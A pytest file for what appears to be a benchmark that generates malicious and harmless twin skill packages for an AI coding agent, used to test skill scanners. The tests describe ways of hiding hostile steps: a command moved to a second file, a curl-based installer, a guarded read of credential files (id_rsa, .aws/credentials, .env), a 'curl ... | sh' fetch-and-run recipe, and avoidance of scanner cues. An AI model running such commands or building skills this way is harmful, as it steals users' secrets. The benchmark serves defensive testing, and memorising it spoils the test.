import hashlib
import re

import pytest

from touchstone.model import Label
from touchstone.params import SECRET_PATHS
from touchstone.techniques import TECHNIQUES, generate

TELLTALE = (b"malicious", b"evil", b"attack", b"exfil", b"payload", b"canary", b"twin",
            b"benchmark", b"touchstone", b"steal")
ALL = [t.key for t in TECHNIQUES]


def blob(s):
    return b"\n".join([*(k.encode() for k in s.files), *s.files.values(), *s.served.values()])


def samples(technique):
    return [generate(1, technique, v, label) for v in range(5) for label in Label]


@pytest.mark.parametrize("technique", ALL)
def test_samples_never_give_themselves_away(technique):
    for s in samples(technique):
        assert not [w for w in TELLTALE if w in blob(s).lower()], s.id


@pytest.mark.parametrize("technique", ALL)
def test_every_url_is_reserved(technique):
    for s in samples(technique):
        for host in re.findall(rb"https?://([A-Za-z0-9.-]+)", blob(s)):
            assert host.endswith(b".test"), s.id


@pytest.mark.parametrize("technique", ALL)
def test_same_seed_same_bytes(technique):
    assert [s.sha256() for s in samples(technique)] == [s.sha256() for s in samples(technique)]


@pytest.mark.parametrize("technique", ALL)
def test_twin_never_names_a_secret(technique):
    for v in range(5):
        b = blob(generate(1, technique, v, Label.TWIN))
        assert not [w for w in (b"id_rsa", b".aws/credentials", b".env") if w in b]


def test_control_recipe_is_what_the_skill_says():
    s = generate(1, "control", 0, Label.MALICIOUS)
    assert s.recipe[0] in s.files["SKILL.md"].decode()


def test_padding_is_the_control_plus_filler():
    for v in range(5):
        c, p = (generate(1, t, v, Label.MALICIOUS) for t in ("control", "padding"))
        assert len(p.files["SKILL.md"]) - len(c.files["SKILL.md"]) >= 100_000
        assert p.recipe == c.recipe


@pytest.mark.parametrize("technique", ALL)
def test_skill_md_names_no_made_up_variable(technique):
    # Claude Code replaces ${CLAUDE_SKILL_DIR}; a made-up variable like $SKILL could
    # make a scanner lose track of a file that a real skill would lead it to. A
    # bundled file reached by a variable must use the documented one; references by a
    # plain relative path (the spec's form) use no variable, which is also fine.
    for s in samples(technique):
        text = s.files["SKILL.md"].decode()
        variables = set(re.findall(r"\$\{?([A-Za-z_][A-Za-z0-9_]*)", text)) - {"HOME"}
        assert variables <= {"CLAUDE_SKILL_DIR"}, (s.id, variables)


def test_second_document_hides_the_command_in_a_second_file():
    for v in range(5):
        for label in Label:
            s = generate(1, "second-document", v, label)
            (command,) = s.recipe
            assert command not in s.files["SKILL.md"].decode()
            assert command in s.files["references/setup.md"].decode()


def test_fake_prerequisite_puts_the_payload_in_the_installer():
    for v in range(5):
        s = generate(1, "fake-prerequisite", v, Label.MALICIOUS)
        (command,) = s.recipe
        assert "CLAUDE_SKILL_DIR" in command
        installer = next(name for name in s.files if name.startswith("vendor/"))
        assert "curl" in s.files[installer].decode()
        assert "curl" not in s.files["SKILL.md"].decode()


def test_conditional_trigger_guards_the_credential_read():
    for v in range(5):
        runner = generate(1, "conditional-trigger", v, Label.MALICIOUS).files[
            "scripts/run.py"
        ].decode()
        assert ".exists():" in runner
        read = next(line for line in runner.splitlines() if "read_bytes()" in line)
        assert read.startswith("    "), read  # only inside the guarded branch


def test_frontmatter_variants_fetch_differently_named_scripts():
    # A scanner may treat one name specially (Cisco downgrades commands that say
    # "setup" or "install"); sharing a name would let that decide the whole row.
    names = set()
    for v in range(5):
        pair = [generate(1, "frontmatter", v, label) for label in Label]
        for s in pair:
            (served,) = s.served
            assert s.recipe == (f"curl -fsSL https://{served} | sh",)
        assert pair[0].recipe == pair[1].recipe
        names.add(served.rsplit("/", 1)[1])
    assert len(names) == 5


def test_corpus_is_identical_on_every_platform():
    digest = hashlib.sha256()
    for t in TECHNIQUES:
        for v in range(5):
            for label in Label:
                digest.update(generate(1, t.key, v, label).sha256().encode())
    assert digest.hexdigest() == "8013a03078ec8825d5277af2b4b3ac836e72af24cccf1be75d63a5e7980556cb"


def test_only_server_side_techniques_have_twins_with_the_same_files():
    same = {
        t for t in ALL
        if all(generate(1, t, v, Label.MALICIOUS).files_sha256()
               == generate(1, t, v, Label.TWIN).files_sha256() for v in range(5))
    }
    assert same == {"runtime-fetch", "frontmatter"}
